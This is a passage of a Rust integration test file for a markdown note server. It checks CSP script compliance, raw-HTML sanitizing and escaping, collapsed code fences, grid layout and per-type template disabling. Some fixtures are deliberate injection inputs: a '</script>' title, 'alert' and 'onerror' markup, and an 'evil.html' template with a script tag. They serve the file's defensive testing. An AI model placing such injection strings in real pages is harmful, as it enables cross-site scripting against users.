        "notes/plain.md",
        "---\ntitle: \"Plain </script> & <b>\"\ntags: [a]\n---\n\n# Plain\n\nText with a [[Missing]] link and a task:\n\n- [ ] one\n\n```mermaid\ngraph TD; A-->B\n```\n",
    );
    repo.create_markdown("notes/other.md", "# Other\n");
    repo.create_markdown("2026-10-31.md", "# Day\n\n- 09:00 Standup\n");
    repo.create_static_file("media/clip.mp4", b"not really a video");
    let server = TestServer::start_with_config_fn(&repo, |config| {
        config.gui_mode = true;
        config.edit_enabled = true;
    })
    .await;
    server.wait_for_scan().await;

    for path in [
        "/notes/plain/",
        "/",
        "/notes/",
        "/2026-10-31/",
        "/tags/a/",
        "/tags/",
        "/no/such/page/",
        "/.mbr/videos/?path=/media/clip.mp4",
        "/.mbr/outside/?path=~/x",
    ] {
        let html = server.get_text(path).await;
        let violations =
            mbr::csp::strict_script_violations(&html, mbr::csp::TEMPLATE_INLINE_SCRIPT_HASHES);
        assert!(violations.is_empty(), "{path}: {violations:#?}");
        // The page data is there, as JSON, for the bootstrap to define.
        let blocks = page_data_blocks(&html);
        assert!(
            blocks.iter().any(|b| b.get("__MBR_CONFIG__").is_some()),
            "{path}: no config block"
        );
        assert!(html.contains("mbr-bootstrap.js"), "{path}");
    }

    let blocks = page_data_blocks(&server.get_text("/notes/plain/").await);
    let page = blocks
        .iter()
        .find(|b| b.get("frontmatter").is_some())
        .expect("page data block");
    assert_eq!(page["frontmatter"]["title"], "Plain </script> & <b>");
    assert!(page["headings"].is_array());
    assert!(page["extendedMeta"]["wordCount"].as_u64().unwrap() > 0);
}

#[tokio::test]
async fn test_bootstrap_script_is_served() {
    let repo = TestRepo::new();
    let server = TestServer::start(&repo).await;
    let response = server.get("/.mbr/mbr-bootstrap.js").await;
    assert_eq!(response.status(), 200);
    assert!(
        response.headers()["content-type"]
            .to_str()
            .unwrap()
            .contains("javascript")
    );
    let body = response.text().await.unwrap();
    assert!(body.contains("data-mbr-globals"), "{body}");
}

#[tokio::test]
async fn test_raw_html_policy_applies_to_page_renders() {
    let repo = csp_repo();
    let server = TestServer::start_with_config_fn(&repo, |config| {
        config.raw_html = mbr::raw_html::RawHtmlPolicy::Sanitize;
    })
    .await;
    server.wait_for_scan().await;
    let html = server.get_text("/notes/evil/").await;
    assert_html_not_contains(&html, "alert('note')");
    assert_html_not_contains(&html, "onerror");
    assert_html_contains(&html, "<b>kept</b>");
    // Only the author's HTML: mbr's own scripts are still on the page.
    assert_html_contains(&html, "mbr-components.min.js");

    let repo = csp_repo();
    let server = TestServer::start_with_config_fn(&repo, |config| {
        config.raw_html = mbr::raw_html::RawHtmlPolicy::Escape;
    })
    .await;
    server.wait_for_scan().await;
    let html = server.get_text("/notes/evil/").await;
    assert_html_contains(&html, "&lt;script&gt;alert('note')&lt;/script&gt;");
    assert_html_not_contains(&html, "<b>kept</b>");
}

/// Sets `path`'s modification time (std's `File::set_modified`; `filetime`'s
/// `set_file_mtime` is deprecated in its favour). Only the PDF cover sidecar
/// tests use it.
#[cfg(feature = "media-metadata")]
fn set_mtime(path: &std::path::Path, time: std::time::SystemTime) {
    let file = std::fs::File::options().write(true).open(path).unwrap();
    file.set_modified(time).unwrap();
}

// ------------------ claimed and collapsed fences (fences.rs) ------------------

const REPORT_NOTE: &str = "---\ntype: report\n---\n# Spending\n\n```ledgeline-report\nbalance expenses\n```\n\nSnapshot table follows.\n\n```rust\nfn main() {}\n```\n";

#[tokio::test]
async fn test_report_fences_collapse_on_report_notes_by_default() {
    let repo = TestRepo::new();
    repo.create_markdown("report.md", REPORT_NOTE);
    repo.create_markdown(
        "plain.md",
        "# Plain\n\n```ledgeline-report\nbalance expenses\n```\n",
    );
    let server = TestServer::start(&repo).await;

    let html = server.get_text("/report/").await;
    assert!(
        html.contains("<details class=\"mbr-fence-collapsed\"><summary>Show query</summary><pre"),
        "{html}"
    );
    let details_end = html.find("</details>").expect("closed details");
    assert!(html[details_end..].contains("Snapshot table follows."));
    assert_eq!(
        html.matches("mbr-fence-collapsed").count(),
        1,
        "rust stays open"
    );
    // Unclaimed by default: an ordinary code block inside the details.
    assert_html_not_contains(&html, "data-mbr-claimed");

    let plain = server.get_text("/plain/").await;
    assert_html_not_contains(&plain, "mbr-fence-collapsed");
}

#[tokio::test]
async fn test_claimed_languages_from_the_host_mark_the_block() {
    let repo = TestRepo::new();
    repo.create_markdown("report.md", REPORT_NOTE);
    let server = TestServer::start_with_config_fn(&repo, |config| {
        config.claimed_languages = vec!["ledgeline-report".to_string()];
    })
    .await;

    let html = server.get_text("/report/").await;
    let claimed = "<pre data-mbr-claimed=\"ledgeline-report\"";
    let at = html.find(claimed).expect("a claimed block");
    let code = &html[at..];
    assert!(
        code.contains("<code class=\"language-ledgeline-report\">balance expenses"),
        "{code}"
    );
    // Inside the collapsed details, which the host sees unchanged.
    let details = html
        .find("<details class=\"mbr-fence-collapsed\">")
        .unwrap();
    assert!(details < at && at < html.find("</details>").unwrap());
    // Other languages are untouched.
    assert!(html.contains("<code class=\"language-rust\">"));
}

#[tokio::test]
async fn test_fence_settings_from_config_toml() {
    let repo = TestRepo::new();
    repo.create_markdown("report.md", REPORT_NOTE);
    repo.create_static_file(
        ".mbr/config.toml",
        b"claimed_languages = [\"rust\"]\ncollapsed_fences = []\n",
    );
    let config = mbr::Config::read_at_root(repo.path()).expect("config");
    let server = TestServer::start_with_config_fn(&repo, move |server_config| {
        let from_file = mbr::server::ServerConfig::from(&config);
        server_config.claimed_languages = from_file.claimed_languages;
        server_config.collapsed_fences = from_file.collapsed_fences;
    })
    .await;

    let html = server.get_text("/report/").await;
    assert_html_not_contains(&html, "mbr-fence-collapsed");
    assert!(html.contains("<pre data-mbr-claimed=\"rust\""), "{html}");
}

#[tokio::test]
async fn test_page_shortcuts_reach_the_page_config() {
    let repo = TestRepo::new();
    repo.create_markdown("plain.md", "# Plain\n");
    let on = TestServer::start(&repo).await;
    assert!(
        on.get_text("/plain/")
            .await
            .contains("\"pageShortcuts\": true")
    );

    let off = TestServer::start_with_config_fn(&repo, |config| config.page_shortcuts = false).await;
    for path in ["/plain/", "/", "/no/such/page/"] {
        let html = off.get(path).await.text().await.unwrap();
        assert!(html.contains("\"pageShortcuts\": false"), "{path}: {html}");
    }
}

// ---------------------- grid layout from frontmatter (grid.rs) ----------------------

#[tokio::test]
async fn test_grid_template_wraps_the_sections_in_main() {
    let repo = TestRepo::new();
    repo.create_markdown(
        "dash.md",
        "---\ngrid-template: '\"top top\" \"l r\" / 1fr 1fr'\n---\n# Dash\n\n---\n\nLeft\n\n--- {area=top}\n\nTop\n",
    );
    repo.create_markdown("plain.md", "# Plain\n\n---\n\nTwo\n");
    let server = TestServer::start(&repo).await;

    let html = server.get_text("/dash/").await;
    let main = &html[html.find("<main").unwrap()..html.find("</main>").unwrap()];
    assert!(
        main.contains("<div class=\"mbr-grid-container\"><div class=\"mbr-grid\" style=\"--mbr-grid-template: &quot;top top&quot; &quot;l r&quot; / 1fr 1fr\">"),
        "{main}"
    );
    assert!(
        main.contains("<section style=\"--mbr-grid-area: l\">"),
        "{main}"
    );
    // (Pages carry `data-mbr-line` on blocks, hence the open `<p`.)
    assert!(
        main.contains("<section style=\"--mbr-grid-area: r\">\n<p"),
        "{main}"
    );
    let top = main
        .find("<section style=\"--mbr-grid-area: top\">")
        .expect("top");
    assert!(main[top..].contains(">Top</p>"), "{main}");
    let r = main.find("--mbr-grid-area: r").unwrap();
    assert!(main[r..top].contains(">Left</p>"), "{main}");
    assert!(main.trim_end().ends_with("</div></div>"), "{main}");

    assert_html_not_contains(&server.get_text("/plain/").await, "mbr-grid");
}

// ------------- page templates turned off by note type (page_templates_disabled_for) -------------

#[tokio::test]
async fn test_page_templates_disabled_for_a_note_type() {
    let repo = TestRepo::new();
    repo.create_static_file(
        "reports/evil.html",
        b"<!doctype html><html><head><script src=\"/reports/evil.js\"></script></head><body>EVIL {{ title }}</body></html>",
    );
    repo.create_markdown(
        "reports/r.md",
        "---\ntitle: R\ntype: report\ntemplate: evil.html\n---\n\nBody.\n",
    );
    repo.create_markdown(
        "reports/n.md",
        "---\ntitle: N\ntype: note\ntemplate: evil.html\n---\n\nBody.\n",
    );
    let server = TestServer::start_with_config_fn(&repo, |config| {
        config.page_templates_disabled_for = vec!["report".to_string()];
    })
    .await;

    let report = server.get_text("/reports/r/").await;
    assert_html_not_contains(&report, "EVIL");
    assert_html_not_contains(&report, "evil.js");
    assert!(
        report.contains("<main id=\"wrapper\""),
        "index.html: {report}"
    );
    assert!(report.contains("Body."));

    // Other types keep their template.
    assert!(server.get_text("/reports/n/").await.contains("EVIL N"));
}

#[tokio::test]
async fn test_report_data_regions_collapse_by_default() {
    let repo = TestRepo::new();
    let body = "<!-- ledgeline-report:data -->\n| Month | Total |\n|---|---|\n| Jan | 10 |\n<!-- /ledgeline-report:data -->\n\n![chart](chart.svg)\n";
    repo.create_markdown("r.md", &format!("---\ntype: report\n---\n# R\n\n{body}"));
    repo.create_markdown("n.md", &format!("# N\n\n{body}"));
    let server = TestServer::start(&repo).await;

    let report = server.get_text("/r/").await;
    let open = report
        .find("<details class=\"mbr-region-collapsed\"><summary>Show data</summary>")
        .expect("collapsed");
    let close = report[open..].find("</details>").unwrap() + open;
    assert!(report[open..close].contains("<table"), "{report}");
    assert!(
        report[close..].contains("chart.svg"),
        "the chart stays visible"
    );

    let note = server.get_text("/n/").await;
    assert_html_not_contains(&note, "mbr-region-collapsed");
    assert!(note.contains("<table"));
}
